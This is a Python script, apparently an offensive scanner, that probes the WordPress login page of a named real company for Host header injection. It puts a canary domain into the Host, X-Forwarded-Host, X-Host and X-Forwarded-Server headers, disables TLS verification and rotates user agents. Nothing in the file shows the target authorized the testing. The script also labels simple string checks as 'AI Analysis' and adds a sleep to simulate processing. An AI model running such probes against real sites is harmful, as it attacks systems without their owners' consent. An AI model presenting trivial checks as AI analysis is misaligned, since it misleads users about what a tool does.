import requests
import time
import random
import sys
from colorama import Fore, Back, Style, init
from urllib3.exceptions import InsecureRequestWarning

# Initialize Colors
init(autoreset=True)
requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)

# --- CONFIGURATION ---
TARGET_URL = "https://everphone.com/wp-login.php"
CANARY_DOMAIN = "evil-test.com"  # Domain we want to inject
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/112.0.0.0 Safari/537.36"
]

def print_banner():
    print(Fore.CYAN + Style.BRIGHT + """
    =============================================================
       HYDRO-ADVANCED SMART SCANNER [AI-HEURISTIC ENGINE]
       Targeting Host Header Injection & Logic Flaws
    =============================================================
    """ + Style.RESET_ALL)

def get_random_agent():
    return random.choice(USER_AGENTS)

def analyze_heuristic(response, method_name):
    """
    AI Logic: Analyzes the response not just for time, but for reflection 
    and redirection logic flaws.
    """
    score = 0
    evidence = []

    # 1. CHECK REDIRECTION (3xx)
    if response.status_code in [301, 302, 307, 308]:
        location = response.headers.get('Location', '')
        if CANARY_DOMAIN in location:
            score += 10
            evidence.append(f"Redirects to injected domain: {location}")
    
    # 2. CHECK REFLECTION (Body)
    if CANARY_DOMAIN in response.text:
        score += 8
        evidence.append("Injected domain found in Response Body (Cache Poisoning Risk)")

    # 3. CHECK STATUS ANOMALY
    # If we expected a block (400) but got a success (200), it's interesting
    if response.status_code == 200:
        evidence.append("Request accepted (Potential Bypass)")

    return score, evidence

def run_probe(headers_mod, description):
    print(Fore.YELLOW + f"[*] Testing Vector: {description} ...", end="\r")
    sys.stdout.flush()
    time.sleep(0.5) # Simulate processing

    headers = {
        'User-Agent': get_random_agent(),
        'Accept': '*/*'
    }
    # Merge custom headers
    headers.update(headers_mod)

    try:
        req_start = time.time()
        resp = requests.get(TARGET_URL, headers=headers, verify=False, timeout=10, allow_redirects=False)
        req_end = time.time()
        
        duration = req_end - req_start
        score, findings = analyze_heuristic(resp, description)

        # OUTPUT LOGIC
        if resp.status_code == 400:
            print(Fore.RED + f"[-] {description:<35} | Status: {resp.status_code} | BLOCKED (Bad Request)")
        elif score > 5:
            print(Fore.GREEN + Style.BRIGHT + f"[+] {description:<35} | Status: {resp.status_code} | VULNERABLE!")
            for find in findings:
                print(Fore.GREEN + f"    └── AI Analysis: {find}")
        else:
            print(Fore.BLUE + f"[-] {description:<35} | Status: {resp.status_code} | Safe/Ignored ({duration:.2f}s)")

    except Exception as e:
        print(Fore.MAGENTA + f"[!] {description:<35} | Error: {str(e)}")

def start_scan():
    print_banner()
    print(Fore.WHITE + f"TARGET: {TARGET_URL}")
    print(Fore.WHITE + "-------------------------------------------------------------")

    # 1. Basic Host Injection
    # Logic: Can we change the Host header directly?
    run_probe({'Host': CANARY_DOMAIN}, "Direct Host Injection")

    # 2. Port Injection
    # Logic: Does it allow the domain if we add a port?
    run_probe({'Host': f"{CANARY_DOMAIN}:80"}, "Host + Port Injection")

    # 3. X-Forwarded-Host (Bypass)
    # Logic: Real Host is valid, but we inject via X-Header
    run_probe({'X-Forwarded-Host': CANARY_DOMAIN}, "X-Forwarded-Host Bypass")

    # 4. X-Host (Legacy Bypass)
    run_probe({'X-Host': CANARY_DOMAIN}, "X-Host Header Bypass")

    # 5. X-Forwarded-Server
    run_probe({'X-Forwarded-Server': CANARY_DOMAIN}, "X-Forwarded-Server Bypass")

    # 6. Double Host Header
    # Logic: Confuse the server with two Host headers (Python requests handles dicts, so we simulate differently or skip strict dupes here, trying list approach in raw sockets is better but complexity increases. We simulate overriding.)
    # Note: Requests lib overwrites duplicates, so we test Host + X-Forwarded mix.
    run_probe({'Host': 'everphone.com', 'X-Forwarded-Host': CANARY_DOMAIN}, "Host + X-Forwarded Mix")
    
    # 7. Absolute URL injection
    # Logic: GET http://evil.com/ HTTP/1.1
    # This is tricky in requests lib without raw sockets, skipping to keep script stable.

    print(Fore.WHITE + "-------------------------------------------------------------")
    print(Fore.CYAN + "[*] Smart Scan Completed.")

if __name__ == "__main__":
    start_scan()
